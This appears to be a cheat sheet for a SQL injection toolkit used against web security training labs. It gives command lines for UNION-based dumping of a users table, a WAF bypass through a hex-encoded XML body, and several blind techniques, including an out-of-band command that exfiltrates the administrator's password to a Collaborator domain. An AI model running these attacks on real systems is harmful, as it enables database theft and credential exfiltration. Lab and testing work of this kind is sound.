# SQLi

Run a UNION first and read the response. If query results reflect, stay in
non-blind. If nothing reflects, drop to a blind oracle. Every module
fingerprints the dialect itself.

```
python -m lib.sqli.union <lab-url> --path /filter --param category --mode version
```

## non-blind — query results reflect in the page

```
# database version
python -m lib.sqli.union <lab-url> --path /filter --param category --mode version

# dump users table (username/password)
python -m lib.sqli.union <lab-url> --path /filter --param category --mode dump

# filter/WAF bypass: same UNION via hex-encoded XML body (--prefix 1 = numeric break-out)
python -m lib.sqli.union <lab-url> --path /product/stock --body '<?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>' --tag productId --prefix 1 --encode hex --mode dump
```

## blind — nothing reflects

`--inj` defaults to the current `--cookie` value; swap to `--param <name>` for a query param.

```
# visible DB error echoes a cast value
python -m lib.sqli.error <lab-url> --path / --cookie TrackingId

# conditional response (body marker)
python -m lib.sqli.blind_bool <lab-url> --path / --cookie TrackingId --probe plain --true-match "Welcome back"

# conditional error (true → 500)
python -m lib.sqli.blind_bool <lab-url> --path / --cookie TrackingId --probe error --true-status 500

# time delay
python -m lib.sqli.blind_time <lab-url> --path / --cookie TrackingId --delay 5 --threshold 2.5

# out-of-band (Burp Pro; Collaborator only): interaction, then exfil
python -m lib.sqli.oob <lab-url> <collaborator-domain> --path / --cookie TrackingId
python -m lib.sqli.oob <lab-url> <collaborator-domain> --path / --cookie TrackingId --expr "SELECT password FROM users WHERE username='administrator'"
```
